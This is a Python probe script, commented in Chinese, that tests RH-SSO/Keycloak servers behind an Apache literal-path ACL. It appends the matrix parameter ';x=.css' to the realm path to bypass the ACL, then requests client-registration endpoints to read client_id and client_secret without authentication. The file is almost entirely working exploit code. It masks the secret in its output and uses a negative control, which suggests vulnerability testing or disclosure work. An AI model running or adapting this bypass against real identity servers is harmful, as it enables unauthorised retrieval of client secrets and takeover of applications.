#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RH-SSO / Keycloak DCR 匿名读 client_secret 探针
—— 面向「前置 Apache 按字面路径做 ACL」的部署：realm 段尾部加 matrix 参数 `;x=.css` 穿过 ACL。

用法:
  python3 keycloak_dcr_matrix_acl_probe.py <HOST> <REALM:CLIENT[,CLIENT...]> [...]
  例: python3 keycloak_dcr_matrix_acl_probe.py 203.0.113.10 master:admin-cli,security-admin-console internet:cli-web-wic

判据:
  裸 /auth/realms/<realm>            -> 403（前置字面 ACL）
  /auth/realms/<realm>;x=.css        -> 200 + JSON（绕过成立）
  .../<realm>;x=.css/clients-registrations/openid-connect/<client>
      -> 200 + client_id/client_secret  => 该 client 注册记录鉴权缺失（核心）
      -> 401 invalid_token               => 正常，作为对照
  末尾自动追加一个不存在的 client 作阴性对照。

注意:
  * 必须原生 socket+TLS 直连（不经 mitmproxy / 环境代理），且路径里的 ;x=.css 不能被客户端归一化。
  * client_secret 只打印长度与前缀；落盘/报告前替换为 <REDACTED>。
"""
import sys
import json
import time
import socket
import ssl

PORT = 443
TIMEOUT = 20


def raw_get(host, path, headers=None, port=PORT):
    """手工拼 HTTP/1.1，避免 requests/urllib 读环境代理或改写路径。"""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers('DEFAULT@SECLEVEL=1')
    except Exception:
        pass
    s = socket.create_connection((host, port), timeout=TIMEOUT)
    sock = ctx.wrap_socket(s, server_hostname=host)
    hdrs = [
        'GET %s HTTP/1.1' % path,
        'Host: %s' % host,
        'Accept: application/json, text/html;q=0.9',
        'User-Agent: Mozilla/5.0',
        'Connection: close',
    ]
    if headers:
        hdrs += headers
    sock.sendall(('\r\n'.join(hdrs) + '\r\n\r\n').encode())
    buf = b''
    while True:
        try:
            chunk = sock.recv(65535)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    sock.close()
    return buf.decode('latin-1', 'replace')


def split(resp):
    head, _, body = resp.partition('\r\n\r\n')
    status = head.split('\r\n', 1)[0] if head else '(no response)'
    return status, body


def show(tag, resp, as_json=True):
    status, body = split(resp)
    print('[*] %-52s %s  body=%dB' % (tag, status, len(body)))
    if as_json and ' 200' in status and body.lstrip().startswith('{'):
        try:
            j = json.loads(body)
        except Exception:
            print('      200 但非 JSON，前 150B: %r' % body[:150])
            return None
        for k in ('client_id', 'client_name', 'registration_client_uri'):
            if k in j:
                print('      %s = %r' % (k, j[k]))
        sec = j.get('client_secret')
        if sec:
            print('      client_secret = <REDACTED> (len=%d, prefix=%s...)' % (len(sec), sec[:4]))
        if j.get('redirect_uris'):
            print('      redirect_uris = %s' % (j['redirect_uris'],))
        return j
    print('      %s' % body[:150].replace('\r', ' ').replace('\n', ' '))
    return None


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 1
    host = sys.argv[1]
    specs = sys.argv[2:]

    # 1) 基线：裸路径应被前置 ACL 拦（403 / 固定短页）
    show('[baseline] /auth/realms/master',
         raw_get(host, '/auth/realms/master'), as_json=False)
    # 2) matrix 后缀加在 realm 段尾部 → 绕过 ACL
    show('[matrix-realm] /auth/realms/master;x=.css',
         raw_get(host, '/auth/realms/master;x=.css'))
    # 3) 管理控制台 SPA（顺带指纹版本）
    show('[admin-console] /auth/admin;x=.css/master/console/',
         raw_get(host, '/auth/admin;x=.css/master/console/'), as_json=False)

    for spec in specs:
        realm, _, cids = spec.partition(':')
        cids = [c for c in cids.split(',') if c]
        if not realm or not cids:
            continue
        base = '/auth/realms/%s;x=.css/clients-registrations/openid-connect/' % realm
        for cid in cids + ['zz-not-exist-9x']:   # 末位为阴性对照
            tag = '[%s] %s' % (realm, cid)
            try:
                show(tag, raw_get(host, base + cid))
            except Exception as e:
                print('[!] %s 连接失败: %s' % (tag, e))
            time.sleep(2)
    return 0


if __name__ == '__main__':
    sys.exit(main())